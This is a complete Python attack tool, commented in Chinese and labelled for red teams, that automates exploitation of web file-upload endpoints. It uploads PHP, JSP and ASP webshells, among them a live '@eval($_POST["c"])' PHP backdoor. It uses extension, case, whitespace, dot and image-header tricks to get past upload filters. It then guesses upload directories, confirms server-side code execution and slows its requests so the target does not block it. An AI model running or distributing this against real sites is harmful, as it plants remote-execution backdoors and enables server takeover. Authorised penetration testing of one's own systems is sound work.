#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
红队文件上传漏洞探测工具 v2.0
用于自动探测文件上传接口的高危缺陷
"""

import requests
import re
import os
import time
import argparse
import json
import urllib.parse
from urllib.parse import urljoin, urlparse, unquote, quote

# 禁用SSL警告
requests.packages.urllib3.disable_warnings()

class UploadScanner:
    def __init__(self, target_url, upload_param='file', proxy=None, timeout=10, 
                 verify_ssl=False, custom_dirs=None, verify_delay=2):
        self.target_url = target_url
        self.upload_param = upload_param
        self.timeout = timeout
        self.verify_ssl = verify_ssl
        self.verify_delay = verify_delay
        self.proxies = {'http': proxy, 'https': proxy} if proxy else None
        self.session = requests.Session()
        self.results = []
        
        # 默认猜解目录
        self.default_dirs = [
            'upload', 'uploads', 'uploaded', 'Upload', 'Uploads',
            'files', 'Files', 'file', 'File',
            'images', 'Images', 'img', 'Img', 'image', 'Image',
            'tmp', 'temp', 'Tmp', 'Temp',
            'cache', 'Cache', 'static', 'Static',
            'public', 'Public', 'assets', 'Assets',
            'media', 'Media', 'attachment', 'attachments',
            'download', 'downloads', 'Download', 'Downloads',
            'data', 'Data', 'storage', 'Storage',
            'userfiles', 'UserFiles', 'user_uploads', 'UserUploads',
            'upfile', 'upfiles', 'Upfile', 'Upfiles',
            'resource', 'resources', 'Resource', 'Resources',
            'pic', 'pics', 'Pic', 'Pics',
            'photo', 'photos', 'Photo', 'Photos',
            'avatar', 'avatars', 'Avatar', 'Avatars',
            'fileupload', 'FileUpload', 'file_upload',
            'admin/upload', 'admin/uploads',
            'api/upload', 'api/uploads',
            'v1/upload', 'v1/uploads',
            'v2/upload', 'v2/uploads',
        ]
        
        # 合并自定义目录
        self.guess_dirs = self.default_dirs.copy()
        if custom_dirs:
            for d in custom_dirs:
                if d not in self.guess_dirs:
                    self.guess_dirs.append(d)
        
        # 上传失败提示关键词
        self.failure_keywords = [
            '失败', 'fail', 'error', '错误',
            '不允许', 'not allowed', 'forbidden',
            '无效', 'invalid', '非法',
            '超过大小', 'exceed', 'too large',
            '类型', 'type', '格式', 'format',
            '拒绝', 'reject', 'deny',
            '无法上传', 'cannot upload', 'failed to upload',
            '文件被阻止', 'file blocked',
            '文件类型', 'file type',
            '文件扩展名', 'extension',
        ]
        
        # 上传成功提示关键词
        self.success_keywords = [
            '成功', 'success', 'ok',
            '完成', 'complete', 'done',
            '上传', 'uploaded',
            '保存', 'saved', 'stored',
            '路径', 'path', 'url', 'location',
        ]
        
    def normalize_url(self, base_url, path):
        """
        完善的URL拼接和特殊字符处理
        """
        # 解码URL编码的路径
        path = unquote(path)
        
        # 如果已经是完整URL，直接返回（先编码特殊字符）
        if path.startswith(('http://', 'https://')):
            # 解析URL并重新编码路径部分
            parsed = urlparse(path)
            # 确保路径中的特殊字符被正确编码，但保留已编码的 %XX
            encoded_path = quote(parsed.path, safe='/%+')
            # 重新构建URL
            new_path = parsed._replace(path=encoded_path)
            return new_path.geturl()
        
        # 处理路径
        # 移除多余的斜杠
        path = re.sub(r'/+', '/', path)
        
        # 处理特殊字符：空格、中文等需要编码
        # 但保留路径分隔符 / 和已编码的 %XX
        def encode_special_chars(match):
            char = match.group(0)
            # 如果是已编码的 %XX，保持不变
            if re.match(r'%[0-9A-Fa-f]{2}', char):
                return char
            # 否则编码
            return quote(char, safe='')
        
        # 编码路径中的特殊字符（除了 / 和 %）
        path = re.sub(r'[^a-zA-Z0-9_./%\-]+', encode_special_chars, path)
        
        # 获取基础URL的路径
        parsed_base = urlparse(base_url)
        base_path = parsed_base.path
        
        # 如果是绝对路径（以 / 开头）
        if path.startswith('/'):
            # 相对于域名
            result = f'{parsed_base.scheme}://{parsed_base.netloc}{path}'
        else:
            # 相对路径，相对于当前目录
            # 获取当前目录（去掉文件名）
            if base_path and not base_path.endswith('/'):
                base_dir = os.path.dirname(base_path)
                if not base_dir.endswith('/'):
                    base_dir += '/'
            else:
                base_dir = base_path if base_path else '/'
            
            # 拼接路径
            full_path = urljoin(base_dir, path)
            # 移除多余的斜杠
            full_path = re.sub(r'/+', '/', full_path)
            
            result = f'{parsed_base.scheme}://{parsed_base.netloc}{full_path}'
        
        return result
    
    def parse_json_response(self, response_text):
        """
        解析JSON响应，提取实际文件名和路径
        """
        extracted = {
            'filenames': [],
            'paths': [],
            'urls': [],
            'success': None
        }
        
        try:
            # 尝试解析JSON
            data = json.loads(response_text)
            
            # 递归查找关键字段
            def find_fields(obj, prefix=''):
                if isinstance(obj, dict):
                    for key, value in obj.items():
                        key_lower = key.lower()
                        
                        # 检查成功字段
                        if key_lower in ['success', 'status', 'code', 'result']:
                            if isinstance(value, bool):
                                extracted['success'] = value
                            elif isinstance(value, (int, str)):
                                # 常见的成功状态码
                                if str(value) in ['1', '200', '0', 'success', 'ok', 'true']:
                                    extracted['success'] = True
                                else:
                                    extracted['success'] = False
                        
                        # 查找文件名相关字段
                        filename_keys = ['filename', 'file_name', 'name', 'savename', 'save_name', 'realname', 'real_name']
                        if key_lower in filename_keys and isinstance(value, str) and value:
                            extracted['filenames'].append(value)
                        
                        # 查找路径相关字段
                        path_keys = ['path', 'filepath', 'file_path', 'savepath', 'save_path', 'dir', 'directory']
                        if key_lower in path_keys and isinstance(value, str) and value:
                            extracted['paths'].append(value)
                        
                        # 查找URL相关字段
                        url_keys = ['url', 'link', 'href', 'src', 'location', 'access_url', 'download_url']
                        if key_lower in url_keys and isinstance(value, str) and value:
                            extracted['urls'].append(value)
                        
                        # 递归处理
                        find_fields(value, f'{prefix}.{key}')
                        
                elif isinstance(obj, list):
                    for i, item in enumerate(obj):
                        find_fields(item, f'{prefix}[{i}]')
            
            find_fields(data)
            
            # 如果JSON中有 data 字段，通常包含实际数据
            if 'data' in data and isinstance(data['data'], (dict, list)):
                find_fields(data['data'], 'data')
            
        except json.JSONDecodeError:
            # 不是纯JSON，但可能包含JSON片段
            json_pattern = r'\{[^{}]*"[^"]*"[^}]*\}'
            matches = re.findall(json_pattern, response_text)
            for match in matches:
                try:
                    fragment_data = json.loads(match)
                    def check_fragment(obj):
                        if isinstance(obj, dict):
                            for key, value in obj.items():
                                key_lower = key.lower()
                                if key_lower in ['filename', 'file_name', 'name'] and isinstance(value, str):
                                    extracted['filenames'].append(value)
                                if key_lower in ['path', 'url', 'link'] and isinstance(value, str):
                                    extracted['paths'].append(value)
                                    extracted['urls'].append(value)
                                check_fragment(value)
                        elif isinstance(obj, list):
                            for item in obj:
                                check_fragment(item)
                    check_fragment(fragment_data)
                except:
                    pass
        
        return extracted
    
    def extract_actual_filenames(self, response, original_filename):
        """
        从响应中提取实际保存的文件名
        很多系统会重命名上传的文件（如添加时间戳、随机字符串等）
        """
        filenames = []
        text = response.text
        
        # 1. 尝试解析JSON响应
        json_data = self.parse_json_response(text)
        filenames.extend(json_data['filenames'])
        
        # 2. 从HTML/文本中提取可能的实际文件名
        # 模式：各种路径或文件名格式
        patterns = [
            # 查找文件名（包含扩展名）
            r'(?:文件名|filename|savename|保存名|实际名)[\"\'\s:：]*([a-zA-Z0-9_\-./]+\.[a-zA-Z0-9]+)',
            # 查找路径中的文件名
            r'[\"\'\s]([a-zA-Z0-9_\-]+_\d{8,}_[a-zA-Z0-9]+\.[a-zA-Z0-9]+)[\"\'\s]',
            # 时间戳格式的文件名
            r'[\"\'\s](\d{10,14}_[a-zA-Z0-9_\-]+\.[a-zA-Z0-9]+)[\"\'\s]',
            # UUID格式的文件名
            r'[\"\'\s]([0-9a-f]{8}[-_]?[0-9a-f]{4}[-_]?[0-9a-f]{4}[-_]?[0-9a-f]{4}[-_]?[0-9a-f]{12}\.[a-zA-Z0-9]+)[\"\'\s]',
            # 查找原始文件名的变体（可能被重命名）
            r'[\"\'\s]([a-zA-Z0-9_\-]*' + re.escape(os.path.splitext(original_filename)[0]) + r'[a-zA-Z0-9_\-]*\.[a-zA-Z0-9]+)[\"\'\s]',
        ]
        
        for pattern in patterns:
            matches = re.findall(pattern, text, re.IGNORECASE)
            for match in matches:
                if match and match not in filenames:
                    # 排除明显不是文件名的内容
                    if not any(x in match.lower() for x in ['javascript:', 'mailto:', 'http://', 'https://', 'www.']):
                        filenames.append(match)
        
        # 3. 从JSON提取的paths和urls中提取文件名
        for path in json_data['paths'] + json_data['urls']:
            # 从路径中提取最后一个组件作为文件名
            filename = os.path.basename(path)
            if filename and '.' in filename and filename not in filenames:
                filenames.append(filename)
        
        # 4. 去重并添加原始文件名作为备选
        if original_filename not in filenames:
            filenames.append(original_filename)
        
        return filenames
    
    def check_upload_success(self, response):
        """
        增强的上传成功判断逻辑
        同时检查状态码和响应内容中的失败/成功提示
        """
        status_code = response.status_code
        text = response.text.lower()
        
        # 1. 先检查JSON响应中的success字段
        json_data = self.parse_json_response(response.text)
        if json_data['success'] is not None:
            return json_data['success']
        
        # 2. 检查失败关键词（优先级更高）
        for keyword in self.failure_keywords:
            if keyword.lower() in text:
                # 排除包含 "success" 但也包含 "failed to detect success" 这类情况
                # 检查是否有明确的失败信息
                fail_patterns = [
                    r'upload.*fail', r'fail.*upload',
                    r'upload.*error', r'error.*upload',
                    r'not.*allow', r'allow.*not',
                    r'invalid.*type', r'type.*invalid',
                    r'file.*reject', r'reject.*file',
                    r'cannot.*upload', r'unable.*upload',
                ]
                for pattern in fail_patterns:
                    if re.search(pattern, text):
                        return False
        
        # 3. 检查成功关键词
        for keyword in self.success_keywords:
            if keyword.lower() in text:
                # 检查是否有明确的成功信息
                success_patterns = [
                    r'upload.*success', r'success.*upload',
                    r'upload.*complete', r'complete.*upload',
                    r'file.*save', r'save.*file',
                    r'path.*:', r'url.*:',
                    r'上传.*成功', r'成功.*上传',
                ]
                for pattern in success_patterns:
                    if re.search(pattern, text):
                        return True
        
        # 4. 根据状态码判断
        # 通常认为这些状态码可能表示成功
        success_codes = [200, 201, 202, 204, 301, 302, 303, 307]
        # 通常认为这些状态码表示失败
        failure_codes = [400, 401, 403, 404, 405, 413, 415, 500, 501, 502, 503]
        
        if status_code in failure_codes:
            return False
        elif status_code in success_codes:
            return True
        
        # 默认：状态码不在已知列表中，保守返回False
        return False
    
    def extract_all_paths(self, response, original_filename, actual_filenames=None):
        """
        从响应中提取所有可能的上传路径
        包括JSON解析、HTML提取、目录猜解等
        """
        paths = []
        text = response.text
        
        # 1. 解析JSON响应
        json_data = self.parse_json_response(text)
        
        # 添加JSON中的URLs
        for url in json_data['urls']:
            if url and url not in paths:
                paths.append(url)
        
        # 添加JSON中的paths
        for path in json_data['paths']:
            if path and path not in paths:
                paths.append(path)
        
        # 2. 从HTML/文本中提取路径
        # 更全面的模式
        html_patterns = [
            # src/href 属性
            r'(?:src|href|data-src|data-href)[\"\']([^\"\']*?(?:\.php|\.php5|\.phtml|\.jsp|\.jspx|\.asp|\.aspx|\.gif|\.jpg|\.jpeg|\.png|\.webp|\.bmp))[\"\']',
            # 独立的URL/路径
            r'(https?://[^\s\"\'<>]+?\.(?:php|php5|phtml|jsp|jspx|asp|aspx|gif|jpg|jpeg|png|webp))',
            r'(/[^\s\"\'<>]+?\.(?:php|php5|phtml|jsp|jspx|asp|aspx|gif|jpg|jpeg|png|webp))',
            # 中文提示中的路径
            r'(?:路径|地址|访问|下载)[^\n]*?([a-zA-Z0-9_\-/.]+\.[a-zA-Z0-9]+)',
            r'(?:file|path|url|link)[^\n]*?([a-zA-Z0-9_\-/.]+\.[a-zA-Z0-9]+)',
        ]
        
        for pattern in html_patterns:
            matches = re.findall(pattern, text, re.IGNORECASE)
            for match in matches:
                if isinstance(match, str):
                    # 排除明显不是路径的内容
                    if not any(x in match.lower() for x in ['javascript:', 'mailto:', '#', 'jquery', 'vue', 'react', 'angular']):
                        if match not in paths:
                            paths.append(match)
        
        # 3. 使用实际文件名进行目录猜解
        filenames_to_use = actual_filenames if actual_filenames else [original_filename]
        
        for filename in filenames_to_use:
            # 直接使用文件名
            if filename not in paths:
                paths.append(filename)
            
            # 结合猜解目录
            for directory in self.guess_dirs:
                # 格式化目录路径
                dir_path = directory.rstrip('/')
                
                # 各种路径组合
                combinations = [
                    f'{dir_path}/{filename}',
                    f'/{dir_path}/{filename}',
                    f'./{dir_path}/{filename}',
                    f'../{dir_path}/{filename}',
                ]
                
                for combo in combinations:
                    if combo not in paths:
                        paths.append(combo)
        
        # 4. 从响应头中提取（如 Location, Content-Location 等）
        for header_name in ['Location', 'Content-Location', 'X-Location']:
            if header_name in response.headers:
                header_value = response.headers[header_name]
                if header_value and header_value not in paths:
                    paths.append(header_value)
        
        # 5. 去重
        paths = list(dict.fromkeys(paths))  # 保持顺序的去重
        
        return paths
    
    def generate_payloads(self):
        """生成各种绕过载荷"""
        payloads = []
        
        # Webshell 内容
        php_shell = '<?php echo md5("uploaded"); @eval($_POST["c"]);?>'
        jsp_shell = '<% out.println(md5("uploaded")); %>'
        asp_shell = '<%=md5("uploaded")%>'
        
        # 基础危险扩展名
        dangerous_exts = [
            ('php', php_shell, 'application/x-php'),
            ('php5', php_shell, 'application/x-php'),
            ('php4', php_shell, 'application/x-php'),
            ('php3', php_shell, 'application/x-php'),
            ('phtml', php_shell, 'application/x-php'),
            ('php7', php_shell, 'application/x-php'),
            ('php8', php_shell, 'application/x-php'),
            ('jsp', jsp_shell, 'application/x-jsp'),
            ('jspx', jsp_shell, 'application/x-jsp'),
            ('jspf', jsp_shell, 'application/x-jsp'),
            ('asp', asp_shell, 'application/x-asp'),
            ('aspx', asp_shell, 'application/x-aspx'),
            ('ascx', asp_shell, 'application/x-asp'),
            ('ashx', asp_shell, 'application/x-asp'),
            ('asmx', asp_shell, 'application/x-asp'),
            ('cer', asp_shell, 'application/x-asp'),
            ('asa', asp_shell, 'application/x-asp'),
        ]
        
        # 双扩展名绕过
        dual_exts = [
            ('php.jpg', php_shell, 'image/jpeg'),
            ('php.png', php_shell, 'image/png'),
            ('php.gif', php_shell, 'image/gif'),
            ('php.jpeg', php_shell, 'image/jpeg'),
            ('php.webp', php_shell, 'image/webp'),
            ('php.bmp', php_shell, 'image/bmp'),
            ('php5.jpg', php_shell, 'image/jpeg'),
            ('phtml.jpg', php_shell, 'image/jpeg'),
            ('jsp.jpg', jsp_shell, 'image/jpeg'),
            ('jspx.jpg', jsp_shell, 'image/jpeg'),
            ('asp.jpg', asp_shell, 'image/jpeg'),
            ('aspx.jpg', asp_shell, 'image/jpeg'),
        ]
        
        # 三扩展名绕过
        triple_exts = [
            ('jpg.php.jpg', php_shell, 'image/jpeg'),
            ('png.php.png', php_shell, 'image/png'),
            ('gif.php.gif', php_shell, 'image/gif'),
        ]
        
        # 大小写绕过
        case_exts = [
            ('Php', php_shell, 'application/x-php'),
            ('PHP', php_shell, 'application/x-php'),
            ('pHp', php_shell, 'application/x-php'),
            ('phP', php_shell, 'application/x-php'),
            ('PHp', php_shell, 'application/x-php'),
            ('PhP', php_shell, 'application/x-php'),
            ('pHP', php_shell, 'application/x-php'),
            ('Phtml', php_shell, 'application/x-php'),
            ('PHTML', php_shell, 'application/x-php'),
            ('Jsp', jsp_shell, 'application/x-jsp'),
            ('JSP', jsp_shell, 'application/x-jsp'),
            ('Asp', asp_shell, 'application/x-asp'),
            ('ASP', asp_shell, 'application/x-asp'),
        ]
        
        # 空格绕过
        space_exts = [
            ('php ', php_shell, 'application/x-php'),
            ('php5 ', php_shell, 'application/x-php'),
            ('php .jpg', php_shell, 'image/jpeg'),
            ('php5 .jpg', php_shell, 'image/jpeg'),
        ]
        
        # 点绕过
        dot_exts = [
            ('php.', php_shell, 'application/x-php'),
            ('php5.', php_shell, 'application/x-php'),
            ('php.jpg.', php_shell, 'image/jpeg'),
            ('php5.jpg.', php_shell, 'image/jpeg'),
            ('php..', php_shell, 'application/x-php'),
            ('php.jpg..', php_shell, 'image/jpeg'),
        ]
        
        # 组合所有基础载荷
        for name, content, mime in dangerous_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dangerous_ext'
            })
        
        for name, content, mime in dual_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dual_ext'
            })
        
        for name, content, mime in triple_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'triple_ext'
            })
        
        for name, content, mime in case_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'case_bypass'
            })
        
        for name, content, mime in space_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'space_bypass'
            })
        
        for name, content, mime in dot_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dot_bypass'
            })
        
        # 图片马载荷
        # GIF89a 头
        gif_magic = b'GIF89a\x01\x00\x01\x00\x80\x01\x00\x00\x00\x00\xff\xff\xff'
        # JPG 头
        jpg_magic = b'\xff\xd8\xff\xe0\x00\x10JFIF'
        # PNG 头
        png_magic = b'\x89PNG\r\n\x1a\n'
        # BMP 头
        bmp_magic = b'BM'
        
        # GIF 图片马
        payloads.append({
            'name': 'shell.gif',
            'content': gif_magic + b'\n' + php_shell.encode(),
            'mime': 'image/gif',
            'ext': 'gif',
            'type': 'image_shell_gif'
        })
        
        payloads.append({
            'name': 'shell.php.gif',
            'content': gif_magic + b'\n' + php_shell.encode(),
            'mime': 'image/gif',
            'ext': 'php.gif',
            'type': 'image_shell_gif_dual'
        })
        
        # JPG 图片马
        payloads.append({
            'name': 'shell.jpg',
            'content': jpg_magic + b'\n' + php_shell.encode(),
            'mime': 'image/jpeg',
            'ext': 'jpg',
            'type': 'image_shell_jpg'
        })
        
        payloads.append({
            'name': 'shell.php.jpg',
            'content': jpg_magic + b'\n' + php_shell.encode(),
            'mime': 'image/jpeg',
            'ext': 'php.jpg',
            'type': 'image_shell_jpg_dual'
        })
        
        # PNG 图片马
        payloads.append({
            'name': 'shell.png',
            'content': png_magic + b'\n' + php_shell.encode(),
            'mime': 'image/png',
            'ext': 'png',
            'type': 'image_shell_png'
        })
        
        payloads.append({
            'name': 'shell.php.png',
            'content': png_magic + b'\n' + php_shell.encode(),
            'mime': 'image/png',
            'ext': 'php.png',
            'type': 'image_shell_png_dual'
        })
        
        return payloads
    
    def try_upload(self, payload):
        """尝试上传单个载荷"""
        try:
            files = {
                self.upload_param: (payload['name'], payload['content'], payload['mime'])
            }
            
            data = {
                'submit': 'upload'
            }
            
            response = self.session.post(
                self.target_url,
                files=files,
                data=data,
                timeout=self.timeout,
                verify=self.verify_ssl,
                proxies=self.proxies,
                allow_redirects=True
            )
            
            return {
                'success': True,
                'response': response,
                'payload': payload
            }
        except Exception as e:
            return {
                'success': False,
                'error': str(e),
                'payload': payload
            }
    
    def verify_execution(self, possible_paths):
        """
        验证文件是否被解析执行
        访问前添加延时
        """
        success_paths = []
        
        # 等待服务器处理文件
        if self.verify_delay > 0:
            print(f"    [*] 等待 {self.verify_delay} 秒后验证执行...")
            time.sleep(self.verify_delay)
        
        for path in possible_paths:
            try:
                # 使用完善的URL拼接
                full_url = self.normalize_url(self.target_url, path)
                
                print(f"    [*] 尝试访问: {full_url}")
                
                response = self.session.get(
                    full_url,
                    timeout=self.timeout,
                    verify=self.verify_ssl,
                    proxies=self.proxies
                )
                
                check_md5 = '1a79a4d60de6718e8e5b326e338ae533'
                if check_md5 in response.text or check_md5.lower() in response.text.lower():
                    print(f"    [+] 代码执行确认!")
                    success_paths.append({
                        'url': full_url,
                        'status_code': response.status_code,
                        'response_preview': response.text[:200] if len(response.text) > 200 else response.text
                    })
                
            except Exception as e:
                print(f"    [-] 访问失败: {str(e)[:50]}")
                continue
        
        return success_paths
    
    def scan(self):
        """执行完整的扫描流程"""
        print(f"{'='*60}")
        print(f"红队文件上传漏洞探测工具 v2.0")
        print(f"{'='*60}")
        print(f"[*] 目标URL: {self.target_url}")
        print(f"[*] 上传参数: {self.upload_param}")
        print(f"[*] 验证延时: {self.verify_delay} 秒")
        print(f"[*] 猜解目录: {len(self.guess_dirs)} 个")
        print(f"{'='*60}")
        print(f"[*] 生成攻击载荷...")
        
        payloads = self.generate_payloads()
        print(f"[*] 共生成 {len(payloads)} 个攻击载荷")
        print(f"{'='*60}")
        
        total = len(payloads)
        success_count = 0
        
        for i, payload in enumerate(payloads, 1):
            print(f"\n[*] 正在测试 ({i}/{total}): {payload['name']}")
            print(f"    类型: {payload['type']}")
            
            result = self.try_upload(payload)
            
            if not result['success']:
                print(f"    [-] 上传请求失败: {result['error']}")
                continue
            
            response = result['response']
            print(f"    [+] 上传请求完成，状态码: {response.status_code}")
            
            # 增强的成功判断
            is_success = self.check_upload_success(response)
            
            if not is_success:
                print(f"    [-] 检测到上传失败提示，跳过验证")
                # 显示响应预览帮助调试
                if len(response.text) > 100:
                    print(f"    [-] 响应预览: {response.text[:100]}...")
                continue
            
            print(f"    [+] 上传可能成功，开始提取路径...")
            
            # 提取实际文件名（可能被系统重命名）
            actual_filenames = self.extract_actual_filenames(response, payload['name'])
            
            if len(actual_filenames) > 1:
                print(f"    [*] 发现可能的实际文件名: {actual_filenames}")
            
            # 提取所有可能的路径
            possible_paths = self.extract_all_paths(
                response, 
                payload['name'], 
                actual_filenames
            )
            
            if possible_paths:
                print(f"    [*] 发现 {len(possible_paths)} 个可能的访问路径")
                if len(possible_paths) > 0:
                    print(f"    [*] 前5个路径: {possible_paths[:5]}")
                
                # 验证执行
                exec_results = self.verify_execution(possible_paths)
                
                if exec_results:
                    for exec_result in exec_results:
                        print(f"\n[!] {'='*50}")
                        print(f"[!] 发现高危漏洞!")
                        print(f"[!] {'='*50}")
                        print(f"[!] 载荷类型: {payload['type']}")
                        print(f"[!] 原始文件名: {payload['name']}")
                        print(f"[!] 访问URL: {exec_result['url']}")
                        print(f"[!] 状态码: {exec_result['status_code']}")
                        print(f"[!] 响应预览: {exec_result['response_preview']}")
                        print(f"[!] {'='*50}\n")
                        
                        success_count += 1
                        self.results.append({
                            'type': payload['type'],
                            'original_filename': payload['name'],
                            'actual_filename': actual_filenames[0] if actual_filenames else payload['name'],
                            'url': exec_result['url'],
                            'status': 'VULNERABLE'
                        })
            else:
                print(f"    [-] 未能从响应中提取任何路径")
            
            # 延迟避免被封
            time.sleep(0.3)
        
        print(f"\n{'='*60}")
        print(f"扫描完成!")
        print(f"{'='*60}")
        print(f"[*] 共测试 {len(payloads)} 个载荷")
        print(f"[*] 发现 {success_count} 个可利用的上传漏洞")
        
        if self.results:
            print(f"\n[!] 漏洞列表:")
            for i, result in enumerate(self.results, 1):
                print(f"  {i}. [{result['type']}]")
                print(f"     原始文件名: {result['original_filename']}")
                print(f"     访问URL: {result['url']}")
        
        print(f"\n{'='*60}")
        return self.results


def main():
    parser = argparse.ArgumentParser(
        description='红队文件上传漏洞探测工具 v2.0',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
示例用法:
  python3 upload_scanner.py -u http://target.com/upload.php
  python3 upload_scanner.py -u http://target.com/upload -p upfile
  python3 upload_scanner.py -u http://target.com/upload --proxy http://127.0.0.1:8080
  python3 upload_scanner.py -u http://target.com/upload --custom-dirs mydir images2
  python3 upload_scanner.py -u http://target.com/upload --verify-delay 3
        '''
    )
    
    parser.add_argument('-u', '--url', required=True, help='目标上传接口URL')
    parser.add_argument('-p', '--param', default='file', help='上传参数名 (默认: file)')
    parser.add_argument('--proxy', help='代理地址 (如: http://127.0.0.1:8080)')
    parser.add_argument('--timeout', type=int, default=10, help='请求超时时间 (默认: 10秒)')
    parser.add_argument('--ssl-verify', action='store_true', help='验证SSL证书 (默认: False)')
    parser.add_argument('--custom-dirs', nargs='+', help='自定义猜解目录，多个目录用空格分隔')
    parser.add_argument('--verify-delay', type=int, default=2, help='上传后验证执行前的延迟秒数 (默认: 2秒)')
    
    args = parser.parse_args()
    
    scanner = UploadScanner(
        target_url=args.url,
        upload_param=args.param,
        proxy=args.proxy,
        timeout=args.timeout,
        verify_ssl=args.ssl_verify,
        custom_dirs=args.custom_dirs,
        verify_delay=args.verify_delay
    )
    
    scanner.scan()


if __name__ == '__main__':
    main()
